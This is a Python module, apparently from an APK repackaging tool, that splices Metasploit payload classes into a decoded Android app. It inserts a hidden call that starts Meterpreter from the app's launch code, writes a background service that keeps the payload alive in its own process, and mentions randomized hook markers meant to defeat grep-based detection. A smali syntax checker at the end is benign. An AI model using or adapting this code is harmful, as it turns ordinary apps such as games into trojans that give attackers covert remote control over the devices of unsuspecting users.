"""Smali hook injection and Metasploit payload class copying."""

from __future__ import annotations

import re
import shutil
from pathlib import Path

from .errors import BuildError

# Marker makes the hook recognisable even though the invoked class is our
# own service (the legacy in-process hook also mentions the Payload class).
HOOK_MARKER = "# apkforge-hook: payload service"
HOOK_LINE = (
    "    invoke-static {p0}, "
    "Lcom/metasploit/stage/PayloadService;->start(Landroid/content/Context;)V"
)
LEGACY_HOOK_LINE = (
    "    invoke-static {p0}, "
    "Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V"
)
PAYLOAD_CLASS = "Lcom/metasploit/stage/Payload;"
PAYLOAD_SIGNATURE = "->start(Landroid/content/Context;)V"
PAYLOAD_PACKAGE = ("com", "metasploit")
PAYLOAD_SERVICE_CLASS = "Lcom/metasploit/stage/PayloadService;"
PAYLOAD_SERVICE_SOURCE = "com.metasploit.stage.PayloadService"
PAYLOAD_SERVICE_FILE = "PayloadService.smali"
ON_CREATE_DESCRIPTOR = "onCreate(Landroid/os/Bundle;)V"

# Declared with android:process=":msf" so the payload outlives crashes in the
# host app's main process (games frequently die on EGL/GLSurfaceView errors).
PAYLOAD_SERVICE_SMALI = """\
.class public Lcom/metasploit/stage/PayloadService;
.super Landroid/app/Service;


# direct methods
.method public constructor <init>()V
    .locals 0

    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    return-void
.end method

.method public static start(Landroid/content/Context;)V
    .locals 2

    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/metasploit/stage/PayloadService;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    invoke-virtual {p0, v0}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;

    return-void
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1

    const/4 v0, 0x0

    return-object v0
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 1

    invoke-static {p0}, Lcom/metasploit/stage/Payload;->start(Landroid/content/Context;)V

    const/4 v0, 0x1

    return v0
.end method
"""


def smali_dirs(decoded_dir: Path) -> list[Path]:
    """Return smali roots, primary `smali/` first, then smali_classesN."""
    directories = [
        path
        for path in decoded_dir.iterdir()
        if path.is_dir()
        and (path.name == "smali" or path.name.startswith("smali_classes"))
    ]
    directories.sort(key=lambda path: (path.name != "smali", path.name))
    return directories


def class_relpath(class_name: str) -> Path:
    return Path(*class_name.split(".")).with_suffix(".smali")


def find_class_file(decoded_dir: Path, class_name: str) -> Path | None:
    relative = class_relpath(class_name)
    for directory in smali_dirs(decoded_dir):
        candidate = directory / relative
        if candidate.is_file():
            return candidate
    return None


def hook_present(class_file: Path, marker: str | None = None) -> bool:
    try:
        text = class_file.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return False
    return (marker or HOOK_MARKER) in text


def _find_method(lines: list[str], descriptor: str) -> tuple[int, int] | None:
    for index, line in enumerate(lines):
        stripped = line.strip()
        if not stripped.startswith(".method") or descriptor not in stripped:
            continue
        for cursor in range(index + 1, len(lines)):
            if lines[cursor].strip() == ".end method":
                return index, cursor
        return index, len(lines)
    return None


def _insertion_point(lines: list[str], start: int, end: int) -> int:
    """Prefer after the onCreate super call, then after .prologue, then locals."""
    for index in range(start, end):
        if "invoke-super" in lines[index] and ON_CREATE_DESCRIPTOR in lines[index]:
            return index + 1
    for index in range(start, end):
        if lines[index].strip() == ".prologue":
            return index + 1
    anchor: int | None = None
    for index in range(start, end):
        stripped = lines[index].strip()
        if stripped.startswith(".locals") or stripped.startswith(".registers"):
            anchor = index
    if anchor is not None:
        return anchor + 1
    # Never place an instruction before the leading directive block; that
    # produces invalid smali (instructions must follow .registers/.locals).
    index = start + 1
    while index < end and lines[index].strip().startswith("."):
        index += 1
    return index


def _superclass(lines: list[str]) -> str:
    for line in lines:
        stripped = line.strip()
        if stripped.startswith(".super "):
            value = stripped[len(".super ") :].strip()
            if value.startswith("L") and value.endswith(";"):
                return value
    return "Landroid/app/Activity;"


def _insert_hook(lines: list[str], index: int, hook_line: str, marker: str) -> None:
    lines.insert(index, marker)
    lines.insert(index + 1, hook_line)


def _synthesize_oncreate(
    lines: list[str], hook_line: str, marker: str
) -> list[str]:
    block = [
        "",
        ".method protected onCreate(Landroid/os/Bundle;)V",
        "    .registers 2",
        "    .prologue",
        f"    invoke-super {{p0, p1}}, {_superclass(lines)}->{ON_CREATE_DESCRIPTOR}",
        marker,
        hook_line,
        "    return-void",
        ".end method",
    ]
    insert_at = len(lines)
    for index in range(len(lines) - 1, -1, -1):
        if lines[index].strip() == ".end class":
            insert_at = index
            break
    return lines[:insert_at] + block + lines[insert_at:]


def inject_hook(
    class_file: Path,
    *,
    hook_line: str | None = None,
    marker: str | None = None,
) -> bool:
    """Insert the payload start call. Returns True when changed.

    `hook_line` and `marker` come from the encrypted pipeline, where the
    entry class is renamed per build by R8 and the comment is randomized so
    it cannot be grepped. The inline pipeline passes neither and gets the
    fixed `com.metasploit.stage.PayloadService` call.

    Re-forging an APK that already carries the legacy in-process hook
    rewrites that line instead of adding a second payload start.
    """
    hook_line = hook_line or HOOK_LINE
    marker = marker or HOOK_MARKER

    text = class_file.read_text(encoding="utf-8")
    if marker in text:
        return False

    if LEGACY_HOOK_LINE in text:
        text = text.replace(LEGACY_HOOK_LINE, f"{marker}\n{hook_line}", 1)
        class_file.write_text(text, encoding="utf-8")
        return True

    lines = text.splitlines()
    method = _find_method(lines, ON_CREATE_DESCRIPTOR)
    if method is None:
        lines = _synthesize_oncreate(lines, hook_line, marker)
    else:
        start, end = method
        _insert_hook(lines, _insertion_point(lines, start, end), hook_line, marker)

    class_file.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return True


def find_payload_source(payload_decoded: Path) -> Path:
    for directory in smali_dirs(payload_decoded):
        candidate = directory.joinpath(*PAYLOAD_PACKAGE)
        if candidate.is_dir():
            return candidate
    raise BuildError(
        "metasploit payload classes not found in the decoded payload APK",
        hint="confirm the payload APK decoded and contains smali/com/metasploit",
    )


def copy_payload_classes(
    payload_decoded: Path,
    target_decoded: Path,
    dex_dir: str | None = None,
) -> Path:
    source = find_payload_source(payload_decoded)
    destination_root = target_decoded / (dex_dir or "smali")
    destination_root.mkdir(parents=True, exist_ok=True)
    destination = destination_root.joinpath(*PAYLOAD_PACKAGE)

    if destination.exists():
        shutil.rmtree(destination)
    shutil.copytree(source, destination)

    if not (destination / "stage" / "Payload.smali").is_file():
        raise BuildError(
            "payload classes copied but com/metasploit/stage/Payload.smali is missing"
        )
    return destination


def write_payload_service(payload_dir: Path) -> Path:
    """Write the out-of-process service class next to the payload classes.

    `payload_dir` is the copied `com/metasploit` directory. The service runs
    in the `:msf` process (declared by the manifest) so a fatal crash in the
    host app's main process does not take Meterpreter down with it.
    """
    stage_dir = payload_dir / "stage"
    if not stage_dir.is_dir():
        raise BuildError(
            "cannot write payload service: copied payload has no stage/ directory",
            hint="run copy_payload_classes before write_payload_service",
        )
    destination = stage_dir / PAYLOAD_SERVICE_FILE
    destination.write_text(PAYLOAD_SERVICE_SMALI, encoding="utf-8")
    return destination

# ---------------------------------------------------------------------------
# Syntax pre-check
# ---------------------------------------------------------------------------

# A dex type descriptor: Lfully/qualified/Name; possibly array-prefixed, or a
# primitive (optionally array-prefixed). 'V' is only legal as a method return.
_CLASS_DESC = r"L[\w$/\-]*;"
_TYPE_DESC = rf"\[*(?:{_CLASS_DESC}|[BCDFIJSZ])"

_DESCRIPTOR_DIRECTIVES = ("super", "implements", "annotation", "subannotation")


def syntax_issues(text: str) -> list[str]:
    """Lightweight smali sanity check. Returns human-readable problems.

    Catches the common edit-time corruptions that would otherwise only
    surface as a cryptic apktool/baksmali parse error during rebuild:
    broken class descriptors (missing ';'), malformed method signatures and
    unbalanced .method/.end method blocks. It is deliberately permissive --
    anything it cannot reason about passes; it only rejects what it can
    prove is wrong.
    """
    issues: list[str] = []
    method_depth = 0
    for lineno, raw in enumerate(text.splitlines(), start=1):
        line = raw.strip()
        if not line or line.startswith("#"):
            if method_depth == 0 and line.startswith(".method"):
                method_depth += 1
            continue
        if line.startswith(".method"):
            method_depth += 1
            issue = _method_signature_issue(line)
            if issue:
                issues.append(f"line {lineno}: {issue}")
            continue
        if line.startswith(".end method"):
            method_depth -= 1
            if method_depth < 0:
                issues.append(f"line {lineno}: .end method without a matching .method")
                method_depth = 0
            continue
        if method_depth > 0:
            continue  # bodies are opcodes/directives too varied to check cheaply
        directive = line.split()[0][1:] if line.startswith(".") else ""
        if directive in ("class", "enum"):
            last = line.split()[-1]
            if not re.fullmatch(_TYPE_DESC, last):
                issues.append(
                    f"line {lineno}: bad class descriptor '{last}' — class descriptors "
                    "end with ';' (e.g. Landroid/app/Activity;)"
                )
        elif directive in _DESCRIPTOR_DIRECTIVES:
            last = line.split()[-1]
            if not re.fullmatch(_TYPE_DESC, last):
                issues.append(f"line {lineno}: bad descriptor '{last}' — expected something like Landroid/app/Activity;")
        elif directive == "field":
            issue = _field_line_issue(line)
            if issue:
                issues.append(f"line {lineno}: {issue}")

    if method_depth > 0:
        issues.append(f"{method_depth} .method block(s) never closed with .end method")
    return issues


def _field_line_issue(line: str) -> str | None:
    # .field <modifiers> name:TypeDesc[ = value]
    value_part = line.split(" = ")[0]
    colon = value_part.rfind(":")
    if colon == -1:
        return None  # primitive field without descriptor info — skip
    desc = value_part[colon + 1 :].strip()
    if desc and not re.fullmatch(_TYPE_DESC, desc):
        return (
            f"bad field descriptor '{desc}' — descriptors end with ';' "
            "(e.g. Landroid/content/Context;)"
        )
    return None


def _method_signature_issue(line: str) -> str | None:
    match = re.match(r"\.method\s+.*\s(\S+)\((.*)\)(\S+)\s*$", line)
    if not match:
        return "malformed .method signature — expected name(params)return"
    params, ret = match.group(2), match.group(3)
    if params and not re.fullmatch(rf"(?:{_TYPE_DESC})*", params):
        return f"bad parameter descriptors '({params})' — each parameter is a type like Landroid/os/Bundle; or I"
    if not re.fullmatch(rf"(?:{_TYPE_DESC}|V)", ret):
        return f"bad return descriptor '{ret}' — must be a type like V, Ljava/lang/String; or [I"
    return None


def scan_smali_tree(
    root: Path, limit: int = 50
) -> list[str]:
    """Check every *.smali under root. Returns at most `limit` issues, each
    formatted as 'relative/path: issue'."""
    issues: list[str] = []
    for path in sorted(root.rglob("*.smali")):
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        for issue in syntax_issues(text):
            rel = path.relative_to(root)
            issues.append(f"{rel}: {issue}")
            if len(issues) >= limit:
                issues.append(f"… (stopped after {limit} problems)")
                return issues
    return issues
